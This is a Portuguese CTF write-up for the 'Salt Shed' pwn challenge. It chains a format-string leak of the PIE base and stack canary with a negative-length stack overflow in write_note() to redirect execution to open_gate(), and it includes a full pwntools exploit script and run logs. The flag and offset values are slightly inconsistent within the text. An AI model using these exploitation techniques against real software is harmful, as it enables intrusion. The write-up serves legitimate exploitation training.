# WriteUp: Salt Shed

## Descrição do Desafio:

**Categoria**: PWN \
**Dificuldade**: Médio \
**Descrição**:

> The city yard keeps its salt orders in a little program on the night shift's terminal. The foreman only opens the gate for the night supervisor, and you aren't him.

## Solução

O desafio nos fornece somente um binário, e antes de qualquer análise é interessante verificar quais são as proteções ativas:

{% code title="checksec" overflow="wrap" lineNumbers="true" %}

```bash
pwndbg> checksec
File:     PATH
Arch:     amd64
RELRO:      Full RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        PIE enabled
Stripped:   No
```

{% endcode %}

E para nossa felicidade ele possui todas as proteções ativadas. Analisando o binário, vemos logo de cara que ele é um simples aplicativo para escrever "notas", com a função `add_order()` sendo responsável por criar uma nota e dar um nome à ela (no máximo 3 notas), a função `show_board()` sendo responsável por imprimir as notas, e a função `write_note()` responsável por escrever a nota.

Existem algumas outras funções como as `read_*` responsáveis por ler algum input nosso, sem nenhuma vulnerabilidade evidentes nelas. Também temos a função `pick()` que serve para escolher alguma das notas, e a função `open_gate()`, que lê a variável de ambiente `SHED_FLAG` e imprime, ou seja, não precisamos invocar um shell. Analisando melhor as funções, duas se destacam: `show_board()` e `write_note()`.

{% code title="vuln" overflow="wrap" lineNumbers="true" %}

```c
void show_board(void) {
  int local_c;

  puts("---- salt orders ----");
  for (local_c = 0; local_c < 4; local_c = local_c + 1) {
    if ((int)(book + (long)local_c * 100 + 0x60) != 0) {
      printf("  %d. ",local_c);
      printf(book + (long)local_c * 100);
      printf("  (%s)\n",book + (long)local_c * 100 + 0x20);
    }
  }
  return;
}

void write_note(void) {
  int iVar1;
  long lVar2;
  long in_FS_OFFSET;
  undefined8 local_68;
  undefined8 local_60;
  undefined8 local_58;
  undefined8 local_50;
  undefined8 local_48;
  undefined8 local_40;
  undefined8 local_38;
  undefined8 local_30;
  long local_20;

  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  lVar2 = pick();
  if (lVar2 != 0) {
    printf("Note length: ");
    iVar1 = read_int();
    if (iVar1 < 0x41) {
      printf("Note: ");
      memset(&local_68,0,0x40);
      read_note(&local_68,iVar1);
      *(undefined8 *)(lVar2 + 0x20) = local_68;
      *(undefined8 *)(lVar2 + 0x28) = local_60;
      *(undefined8 *)(lVar2 + 0x30) = local_58;
      *(undefined8 *)(lVar2 + 0x38) = local_50;
      *(undefined8 *)(lVar2 + 0x40) = local_48;
      *(undefined8 *)(lVar2 + 0x48) = local_40;
      *(undefined8 *)(lVar2 + 0x50) = local_38;
      *(undefined8 *)(lVar2 + 0x58) = local_30;
      *(undefined1 *)(lVar2 + 0x5f) = 0;
      puts("Noted.");
    }
    else {
      puts("Notes are 64 characters at most.");
    }
  }
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return;
}
```

{% endcode %}

Na função `show_board()` há uma sequência de 3 `printf`, e no caso, o segundo é uma chamada no formato `printf(var)`, que é uma vulnerabilidade de Format String, ou seja, conseguimos vazar endereços da pilha por meio dele.

{% hint style="info" %}

Por meio do Format String Bug também é possível realizar escritas arbitrárias, e até seria possível reescrever o endereço de retorno da função por ele, porém quando o valor à ser escrito é muito grande (como um endereço de 8 bytes) a abordagem é praticamente inviável.

{% endhint %}

Com o Format String Bug é possível vazar algum endereço do binário, permitindo que o PIE seja contornado, e também é possível vazar o canário, já que ele também fica na pilha. Ainda não temos como manipular o fluxo de execução, mesmo com esses leaks, e aí que entra a `write_note()`. Visualmente ela parece fazer todas as verificações necessárias, principalmente ao barrar que o tamanho do input seja no máximo `0x40`. Mas perceba a verificação `if (iVar < 0x41)`, ela está apenas verificando se o número é menor, ou seja, podemos digitar números negativos, como `-1000`.

Olhando a função `read_note()`, ela lê caracteres da entrada até que a quantidade lida seja igual ao número especificado. Porém, como o número que queremos passar é negativo, essa condição nunca vai acontecer, e por isso ela irá ler a quantidade que quisermos, desde que o número seja negativo. Dentro do loop da leitura, há verificações se o caractere lido foi `\n` ou se a função não conseguiu ler nada, e se essas condições forem verdadeiras, o loop é encerrado e com isso não ficamos travados nele.

{% code title="read_note" overflow="wrap" lineNumbers="true" %}

```c
int read_note(long param_1,int param_2) {
  ssize_t sVar1;
  long in_FS_OFFSET;
  char local_15;
  int local_14;
  long local_10;

  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  local_14 = 0;
  while (local_14 != param_2) {
    sVar1 = read(0,&local_15,1);
    if ((sVar1 != 1) || (local_15 == '\n')) break;
    *(char *)(local_14 + param_1) = local_15;
    local_14 = local_14 + 1;
  }
  if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return local_14;
}
```

{% endcode %}

Com isso sabemos o que fazer, precisamos vazar um endereço do binário e o canário para realizarmos um Buffer Overflow, redirecionando o fluxo de execução para a função `open_gate()`. Para vazar os endereços, basta digitar um monte de `%p` no nome da nota e depois verificar os valores com o `show_board()`. Logo de cara vemos que o segundo endereço é do binário, com offset `0x4040`.

{% code title="leak" overflow="wrap" lineNumbers="true" %}

```bash
Tulsa City Yard, salt shed. Night shift order book.

1) new order  2) board  3) note  4) leave
> 1
Truck name: %p %p %p %p %p %p %p %p
Order 0 is on the board.

1) new order  2) board  3) note  4) leave
> 2
---- salt orders ----
  0. 0x7fffffffd870 0x555555558040 (nil) 0x5 (nil) 0x7fffffffda40 0xd80a7400 0x7fffffffda40
```

{% endcode %}

{% code title="offset" overflow="wrap" lineNumbers="true" %}

```bash
pwndbg> vmmap 0x555555558040
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
               Start                End Perm     Size  Offset File (set vmmap-prefer-relpaths on)
      0x555555557000     0x555555558000 r--p     1000    2000 salt_shed
►     0x555555558000     0x555555559000 rw-p     1000    3000 salt_shed +0x40
      0x7ffff7da7000     0x7ffff7daa000 rw-p     3000       0 [anon_7ffff7da7]
pwndbg> vmmap
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
             Start                End Perm     Size  Offset File (set vmmap-prefer-relpaths on)
    0x555555554000     0x555555555000 r--p     1000       0 salt_shed
    0x555555555000     0x555555556000 r-xp     1000    1000 salt_shed
    0x555555556000     0x555555557000 r--p     1000    2000 salt_shed
    0x555555557000     0x555555558000 r--p     1000    2000 salt_shed
    0x555555558000     0x555555559000 rw-p     1000    3000 salt_shed
```

{% endcode %}

O Pwndbg nos informa que o offset dele é `0x3040`, porém isso é em relação ao início do segmento executável, e não do início do binário. Logo de cara não é possível identificar o canário nessa sequência e digitar mais caracteres não adiantaria pois bateria no limite de leitura. Então é necessário usar o caractere de posição `$`. Colocando um breakpoint em cima do `printf` e imprimindo a pilha com `x/100x $rsp`, é possível notar que o 6 endereço vazado é o topo da pilha, e procurando o canário na pilha (seu valor pode ser verificado com `canary`) encontramos ele na posição 26, logo a posição dele no formato é 31.

{% code title="final_leak" overflow="wrap" lineNumbers="true" %}

```bash
1) new order  2) board  3) note  4) leave
> 1
Truck name: %2$p %31$p
Order 1 is on the board.

1) new order  2) board  3) note  4) leave
> 2
---- salt orders ----
  0. 0x7fffffffd870 0x555555558040 (nil) 0x5 (nil) 0x7fffffffda40 0xd80a7400 0x7fffffffda40 (no note)
  1. 0x555555558040 0xa3152112d80a7400
```

{% endcode %}

Pronto, temos o leak do binário e do canário, agora basta estourar o buffer e redirecionar o fluxo de execução. A quantidade de bytes para escrever até cada um dos valores é feita através do Pwndbg e análise da pilha da função `write_note()`, no caso, para o canário precisamos escrever 72 bytes e após ele mais 24 bytes até o endereço de retorno.

{% hint style="info" %}

Chamadas da libc exigem que a pilha esteja alinhada quando elas são usadas. Normalmente, na nossa máquina local isso não é um problema e a função executa normalmente, porém quando estamos mandando o payload para um servidor remoto, elas não executam e acaba ficando bem difícil descobrir o porque sem o debug, então sempre tenha em mente o alinhamento.

No caso, seguindo as convenções de chamada da arquitetura 64-bits, os endereços de retorno sempre estão em um endereço da pilha que finalize com `0x8`, e aí no prólogo de cada função, existe a instrução `PUSH RBP` que empilha o RBP e faz o topo da pilha ficar num endereço que finalize com `0x0`, ou seja, alinhada. Se reescrevermos o endereço de retorno diretamente para a `open_gate()`, quando o `PUSH RBP` executar, o topo da pilha vai estar num endereço que finaliza com `0x8`. Para resolver isso basta usar um gadget de retorno, ou seja, primeiros reescrevemos o endereço para ir em uma instrução `RET` e em seguida colocamos o endereço da função.

{% endhint %}

{% hint style="warning" %}

No servidor, por algum motivo, o canário não está na posição 31, mas após alguns testes variando a posição, encontramos ele na posição 29.

{% endhint %}

A solução em Python fica assim:

{% code title="solve.py" overflow="wrap" lineNumbers="true" %}

```py
#!/usr/bin/env python3

from pwn import *

exe = context.binary = ELF("salt_shed")
context.gdb_binary = "pwndbg"
context.log_level = "debug" if args.DEBUG else "info"


def conn():
    if args.LOCAL:
        io = process([exe.path])
        if args.GDB:
            gdb.attach(io)
    else:
        host = args.HOST or "127.0.0.1"
        port = int(args.PORT or 1337)
        io = remote(host, port)

    return io


def main():
    io = conn()

    if args.GDB:
        input("PAUSE")

    # Leaking address and canary.
    io.sendlineafter(b"leave\n> ", b"1")
    io.sendlineafter(b"Truck name: ", b"%2$p %29$p")  # Local canary = %31$p
    io.sendlineafter(b"leave\n> ", b"2")
    io.recvuntil(b"0. ")

    leaks = str(io.recvuntil(b" (", drop=True).decode())
    leaks = leaks.split(" ")

    exe.address = int(leaks[0][2:], 16) - 0x4040
    canary = int(leaks[1][2:], 16)
    print(f"Leaks: {hex(exe.address)} -- {hex(canary)}")

    if args.GDB:
        input("PAUSE")

    # Stack overflow -- Ret2Win
    io.sendlineafter(b"leave\n> ", b"3")
    io.sendlineafter(b"number: ", b"0")
    io.sendlineafter(b"length: ", b"-1000")

    payload = (
        b"A" * 72
        + p64(canary)
        + b"A" * 24
        + p64(exe.address + 0x1016)     # RET gadget.
        + p64(exe.symbols["open_gate"])
    )
    io.sendlineafter(b"Note: ", payload)

    # Flag -- TUCTF{s4lt_th3_r04ds_n0t_th3_st4ck_fd07971d}
    print(io.recvall().decode())


if __name__ == "__main__":
    main()
```

{% endcode %}

E executando obtemos a flag: `TUCTF{s4lt_th3_r04ds_n0t_th3_st4ck_fd07971d}`.

{% code title="flag" overflow="wrap" lineNumbers="true" %}

```bash
[*] 'PATH'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    Stripped:   No
[+] Opening connection to chal.tuctf.com on port 30008: Done
Leaks: 0x55ab010fd000 -- 0x728354107cef3f00
[+] Receiving all data: Done (107B)
[*] Closed connection to chal.tuctf.com port 30008
Noted.

The gate rolls open and the foreman hands you a slip: TUCTF{s4lt_th3_r04ds_n0t_th3_st4ck_df48806f}
```

{% endcode %}

## Autor da WriteUp

[Membro de Exploitation - HenriUz](https://github.com/HenriUz)
